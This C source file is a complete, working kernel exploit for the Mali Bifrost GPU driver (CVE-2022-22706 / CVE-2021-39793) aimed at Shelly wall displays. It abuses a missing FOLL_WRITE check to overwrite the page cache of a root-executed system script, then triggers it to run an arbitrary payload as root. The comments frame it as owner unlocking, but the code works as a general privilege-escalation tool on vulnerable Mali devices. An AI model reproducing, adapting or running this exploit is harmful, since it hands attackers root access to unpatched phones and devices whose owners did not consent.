/*
 * se_mali_root roots the gen2 shelly wall display over adb as the shell user
 * rk3326/rk3566 mali bifrost kbase g7p1 cve 2022 22706 / cve 2021 39793
 *
 * kbase_jd_user_buf_pin_pages picks FOLL_WRITE from KBASE_REG_GPU_WR only and skips
 * KBASE_REG_CPU_WR. so import a user buffer CPU_WR with no GPU_WR and the pin runs
 * without FOLL_WRITE but the cpu mapping is still writable. swap the source to a read
 * only file mapping before the lazy pin and you get a writable mapping of that files
 * page cache.
 *
 * aim it at /system/bin/check_stargate_update.sh which init runs as root on setprop
 * cloud.shelly.update_arrived. replace its first page in the cache with a tiny script
 * that runs /data/local/tmp/se_root.sh as root. nothing hits disk and a reboot drops it.
 *
 * note to shelly / allterco. this only lets the owner run their own software on a display
 * they bought. please ship an official unlock instead of closing it with a kernel or
 * selinux update. that makes this pointless and is easier for everyone.
 *
 * build (android ndk arm64)
 *   aarch64-linux-android30-clang -static -Os -o se_mali_root se_mali_root.c
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

#define PAGE_SZ 4096

#define KBASE_IOCTL_TYPE 0x80

struct kbase_ioctl_version_check {
    uint16_t major;
    uint16_t minor;
};
#define KBASE_IOCTL_VERSION_CHECK \
    _IOWR(KBASE_IOCTL_TYPE, 0, struct kbase_ioctl_version_check)

struct kbase_ioctl_set_flags {
    uint32_t create_flags;
};
#define KBASE_IOCTL_SET_FLAGS \
    _IOW(KBASE_IOCTL_TYPE, 1, struct kbase_ioctl_set_flags)

struct kbase_ioctl_job_submit {
    uint64_t addr;
    uint32_t nr_atoms;
    uint32_t stride;
};
#define KBASE_IOCTL_JOB_SUBMIT \
    _IOW(KBASE_IOCTL_TYPE, 2, struct kbase_ioctl_job_submit)

union kbase_ioctl_mem_alloc {
    struct {
        uint64_t va_pages;
        uint64_t commit_pages;
        uint64_t extension;
        uint64_t flags;
    } in;
    struct {
        uint64_t flags;
        uint64_t gpu_va;
    } out;
};
#define KBASE_IOCTL_MEM_ALLOC \
    _IOWR(KBASE_IOCTL_TYPE, 5, union kbase_ioctl_mem_alloc)

union kbase_ioctl_mem_import {
    struct {
        uint64_t flags;
        uint64_t phandle;
        uint32_t type;
        uint32_t padding;
    } in;
    struct {
        uint64_t flags;
        uint64_t gpu_va;
        uint64_t va_pages;
    } out;
};
#define KBASE_IOCTL_MEM_IMPORT \
    _IOWR(KBASE_IOCTL_TYPE, 22, union kbase_ioctl_mem_import)

struct kbase_ioctl_soft_event_update {
    uint64_t event;
    uint32_t new_status;
    uint32_t flags;
};
#define KBASE_IOCTL_SOFT_EVENT_UPDATE \
    _IOW(KBASE_IOCTL_TYPE, 28, struct kbase_ioctl_soft_event_update)

struct base_mem_import_user_buffer {
    uint64_t ptr;
    uint64_t length;
};

struct base_jd_udata {
    uint64_t blob[2];
};

struct base_dependency {
    uint8_t atom_id;
    uint8_t dependency_type;
};

struct base_jd_atom_v2 {
    uint64_t jc;
    struct base_jd_udata udata;
    uint64_t extres_list;
    uint16_t nr_extres;
    uint8_t jit_id[2];
    struct base_dependency pre_dep[2];
    uint8_t atom_number;
    uint8_t prio;
    uint8_t device_nr;
    uint8_t jobslot;
    uint32_t core_req;
    uint8_t renderpass_id;
    uint8_t padding[7];
};

struct base_external_resource {
    uint64_t ext_resource;
};

#define BASE_MEM_IMPORT_TYPE_USER_BUFFER 3
#define BASE_MEM_PROT_CPU_RD (1ULL << 0)
#define BASE_MEM_PROT_CPU_WR (1ULL << 1)
#define BASE_MEM_PROT_GPU_RD (1ULL << 2)
#define BASE_MEM_PROT_GPU_WR (1ULL << 3)
#define BASE_MEM_CACHED_CPU (1ULL << 12)
#define BASE_MEM_SAME_VA (1ULL << 13)
#define BASE_MEM_MAP_TRACKING_HANDLE (3ULL << 12)

#define BASE_JD_REQ_EXTERNAL_RESOURCES (1U << 8)
#define BASE_JD_REQ_SOFT_JOB (1U << 9)
#define BASE_JD_REQ_SOFT_EVENT_WAIT (BASE_JD_REQ_SOFT_JOB | 0x5)
#define BASE_JD_SOFT_EVENT_SET 1
#define BASE_JD_SOFT_EVENT_RESET 0

_Static_assert(sizeof(struct base_jd_atom_v2) == 56, "bad atom layout");

#define DEFAULT_TARGET "/system/bin/check_stargate_update.sh"
#define DEFAULT_PAYLOAD "/data/local/tmp/se_root.sh"
#define DEFAULT_LOG "/data/local/tmp/se_root.log"
#define DEFAULT_RC "/data/local/tmp/se_root.rc"
#define TRIGGER_VALUE "se_mali_root"

static int verbose;

static void die(const char *what) {
    fprintf(stderr, "[-] %s: %s\n", what, strerror(errno));
    exit(1);
}

static void note(const char *fmt, ...) {
    va_list ap;
    if (!verbose)
        return;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
}

int main(int argc, char **argv) {
    const char *target = DEFAULT_TARGET;
    const char *payload = DEFAULT_PAYLOAD;
    const char *logpath = DEFAULT_LOG;
    const char *rcpath = DEFAULT_RC;
    int wait_secs = 300;
    int fd = -1, mali_fd = -1;
    void *file_map = MAP_FAILED, *anon = MAP_FAILED, *writable = MAP_FAILED;
    void *event_page = MAP_FAILED, *tracking = MAP_FAILED;
    unsigned char orig[PAGE_SZ], verify[PAGE_SZ], script[PAGE_SZ];
    ssize_t n;
    int i;
    int rc = 1;
    int triggered = 0;

    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-v")) verbose = 1;
        else if (!strcmp(argv[i], "-t") && i + 1 < argc) target = argv[++i];
        else if (!strcmp(argv[i], "-p") && i + 1 < argc) payload = argv[++i];
        else if (!strcmp(argv[i], "-l") && i + 1 < argc) logpath = argv[++i];
        else if (!strcmp(argv[i], "-r") && i + 1 < argc) rcpath = argv[++i];
        else if (!strcmp(argv[i], "-w") && i + 1 < argc) wait_secs = atoi(argv[++i]);
        else {
            fprintf(stderr, "usage: %s [-v] [-t target] [-p payload] [-l log] [-r rc] [-w secs]\n", argv[0]);
            return 1;
        }
    }

    if (strlen(payload) > 200 || strlen(logpath) > 200 || strlen(rcpath) > 200) {
        fprintf(stderr, "[-] path too long\n");
        return 1;
    }

    /* the new first page. padded with newlines so the rest of the old page never
     * parses and exit 0 stops before the later pages still left in the file */
    memset(script, '\n', sizeof(script));
    n = snprintf((char *)script, sizeof(script),
        "#!/system/bin/sh\n"
        "umask 022\n"
        "[ -z \"$1\" ] && exit 0\n"
        "setprop cloud.shelly.update_arrived \"\"\n"
        "if [ -f %s ]; then\n"
        "  /system/bin/sh %s > %s 2>&1\n"
        "  echo $? > %s\n"
        "else\n"
        "  id > %s 2>&1\n"
        "  echo 127 > %s\n"
        "fi\n"
        "chmod 644 %s %s 2>/dev/null\n"
        "exit 0\n",
        payload, payload, logpath, rcpath, logpath, rcpath, logpath, rcpath);
    if (n <= 0 || (size_t)n >= sizeof(script)) {
        fprintf(stderr, "[-] script too long\n");
        return 1;
    }

    // read the targets first page and map it read only
    fd = open(target, O_RDONLY);
    if (fd < 0) die("open target");
    n = pread(fd, orig, sizeof(orig), 0);
    if (n <= 0) die("pread target");
    memset(orig + n, 0, sizeof(orig) - (size_t)n);
    file_map = mmap(NULL, PAGE_SZ, PROT_READ, MAP_SHARED, fd, 0);
    if (file_map == MAP_FAILED) die("mmap target");
    close(fd);
    fd = -1;

    // drop a stale done marker
    unlink(rcpath);

    // open mali and set up a context on uk api 11.31
    mali_fd = open("/dev/mali0", O_RDWR);
    if (mali_fd < 0) die("open /dev/mali0");

    struct kbase_ioctl_version_check vc = { .major = 11, .minor = 31 };
    if (ioctl(mali_fd, KBASE_IOCTL_VERSION_CHECK, &vc) < 0) die("VERSION_CHECK");
    note("[*] kbase UK version %u.%u\n", vc.major, vc.minor);

    struct kbase_ioctl_set_flags sf = { .create_flags = 0 };
    if (ioctl(mali_fd, KBASE_IOCTL_SET_FLAGS, &sf) < 0) die("SET_FLAGS");

    // needed before any other mali mmap on api 11.15 and up
    tracking = mmap(NULL, PAGE_SZ, PROT_NONE, MAP_SHARED, mali_fd,
                    (off_t)BASE_MEM_MAP_TRACKING_HANDLE);
    if (tracking == MAP_FAILED) die("mmap tracking");

    /* soft event page kept on RESET so the atom stays queued and the imported pages
     * stay pinned while we write */
    union kbase_ioctl_mem_alloc event_alloc;
    memset(&event_alloc, 0, sizeof(event_alloc));
    event_alloc.in.va_pages = 1;
    event_alloc.in.commit_pages = 1;
    event_alloc.in.flags = BASE_MEM_PROT_CPU_RD | BASE_MEM_PROT_CPU_WR |
                           BASE_MEM_PROT_GPU_RD | BASE_MEM_PROT_GPU_WR |
                           BASE_MEM_SAME_VA;
    if (ioctl(mali_fd, KBASE_IOCTL_MEM_ALLOC, &event_alloc) < 0) die("MEM_ALLOC event");
    event_page = mmap(NULL, PAGE_SZ, PROT_READ | PROT_WRITE, MAP_SHARED, mali_fd,
                      (off_t)event_alloc.out.gpu_va);
    if (event_page == MAP_FAILED) die("mmap event");
    *(volatile unsigned char *)event_page = BASE_JD_SOFT_EVENT_RESET;

    /* a plain writable anon page imported CPU_WR but not GPU_WR so the later pin runs
     * without FOLL_WRITE */
    anon = mmap(NULL, PAGE_SZ, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS,
                -1, 0);
    if (anon == MAP_FAILED) die("mmap anon");

    struct base_mem_import_user_buffer imp_desc = {
        .ptr = (uint64_t)(uintptr_t)anon,
        .length = PAGE_SZ,
    };
    union kbase_ioctl_mem_import imp;
    memset(&imp, 0, sizeof(imp));
    imp.in.flags = BASE_MEM_PROT_CPU_RD | BASE_MEM_PROT_CPU_WR | BASE_MEM_PROT_GPU_RD | BASE_MEM_CACHED_CPU;
    imp.in.phandle = (uint64_t)(uintptr_t)&imp_desc;
    imp.in.type = BASE_MEM_IMPORT_TYPE_USER_BUFFER;
    imp.in.padding = 0;
    if (ioctl(mali_fd, KBASE_IOCTL_MEM_IMPORT, &imp) < 0) die("MEM_IMPORT");
    note("[*] imported cookie=0x%llx pages=%llu\n",
         (unsigned long long)imp.out.gpu_va, (unsigned long long)imp.out.va_pages);

    // swap the anon page for the read only file mapping before the lazy pin
    if (munmap(anon, PAGE_SZ) < 0) die("munmap anon");
    if (mremap(file_map, PAGE_SZ, PAGE_SZ, MREMAP_MAYMOVE | MREMAP_FIXED, anon) ==
        MAP_FAILED)
        die("mremap target");
    file_map = MAP_FAILED; /* moved to anon */

    // cpu mapping of the imported region which is also its gpu va (same_va)
    size_t writable_len = (size_t)imp.out.va_pages * PAGE_SZ;
    writable = mmap(NULL, writable_len, PROT_READ | PROT_WRITE, MAP_SHARED, mali_fd,
                    (off_t)imp.out.gpu_va);
    if (writable == MAP_FAILED) die("mmap imported");

    /* job with EXT_RES and SOFT_EVENT_WAIT so pre_external_resources calls the buggy
     * kbase_jd_user_buf_pin_pages on our file mapping */
    struct base_external_resource ext = {
        .ext_resource = (uint64_t)(uintptr_t)writable,
    };
    struct base_jd_atom_v2 atom;
    memset(&atom, 0, sizeof(atom));
    atom.jc = (uint64_t)(uintptr_t)event_page;
    atom.extres_list = (uint64_t)(uintptr_t)&ext;
    atom.nr_extres = 1;
    atom.atom_number = 1;
    atom.core_req = BASE_JD_REQ_EXTERNAL_RESOURCES | BASE_JD_REQ_SOFT_EVENT_WAIT;
    struct kbase_ioctl_job_submit submit = {
        .addr = (uint64_t)(uintptr_t)&atom,
        .nr_atoms = 1,
        .stride = (uint32_t)sizeof(atom),
    };
    if (ioctl(mali_fd, KBASE_IOCTL_JOB_SUBMIT, &submit) < 0) die("JOB_SUBMIT");

    /* fault the mapping so kbase_cpu_vm_fault maps the pinned file page writable then
     * drop the script into the page cache */
    memcpy(writable, script, sizeof(script));

    // check the cache really took the script
    fd = open(target, O_RDONLY);
    if (fd < 0) die("reopen target");
    n = pread(fd, verify, sizeof(verify), 0);
    close(fd);
    if (n <= 0 || memcmp(verify, script, sizeof(script)) != 0) {
        fprintf(stderr, "[-] page cache patch did not take\n");
        goto out;
    }
    note("[*] %s patched in page cache\n", target);

    // trigger inits root exec of check_stargate_update.sh
    if (system("/system/bin/setprop cloud.shelly.update_arrived " TRIGGER_VALUE) != 0) {
        fprintf(stderr, "[-] setprop trigger failed\n");
        goto out;
    }
    triggered = 1;
    printf("[*] triggered root payload, waiting for %s ...\n", rcpath);
    fflush(stdout);

    for (i = 0; i < wait_secs; i++) {
        if (access(rcpath, F_OK) == 0)
            break;
        sleep(1);
    }
    if (i >= wait_secs) {
        fprintf(stderr, "[-] payload did not finish in %d s\n", wait_secs);
        goto out;
    }

    // read the payload exit code root wrote
    fd = open(rcpath, O_RDONLY);
    if (fd >= 0) {
        char buf[64];
        ssize_t r = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (r > 0) {
            buf[r] = 0;
            rc = atoi(buf);
        } else {
            rc = 1;
        }
    }
    printf("[*] payload rc=%d (log: %s)\n", rc, logpath);
    fflush(stdout);

out:
    // put the old first page back in the cache nothing goes to disk
    if (writable != MAP_FAILED) {
        memcpy(writable, orig, sizeof(orig));
        if (verbose) {
            fd = open(target, O_RDONLY);
            if (fd >= 0) {
                if (pread(fd, verify, sizeof(verify), 0) == (ssize_t)sizeof(orig) &&
                    memcmp(verify, orig, sizeof(orig)) == 0)
                    note("[*] page cache restored\n");
                close(fd);
            }
        }
    }

    // finish the pending atom so the driver unpins cleanly
    if (mali_fd >= 0 && event_page != MAP_FAILED) {
        struct kbase_ioctl_soft_event_update upd = {
            .event = (uint64_t)(uintptr_t)event_page,
            .new_status = BASE_JD_SOFT_EVENT_SET,
            .flags = 0,
        };
        ioctl(mali_fd, KBASE_IOCTL_SOFT_EVENT_UPDATE, &upd);
    }
    if (writable != MAP_FAILED) munmap(writable, writable_len);
    if (anon != MAP_FAILED) munmap(anon, PAGE_SZ);
    if (event_page != MAP_FAILED) munmap(event_page, PAGE_SZ);
    if (tracking != MAP_FAILED) munmap(tracking, PAGE_SZ);
    if (mali_fd >= 0) close(mali_fd);

    return (triggered && rc == 0) ? 0 : 1;
}
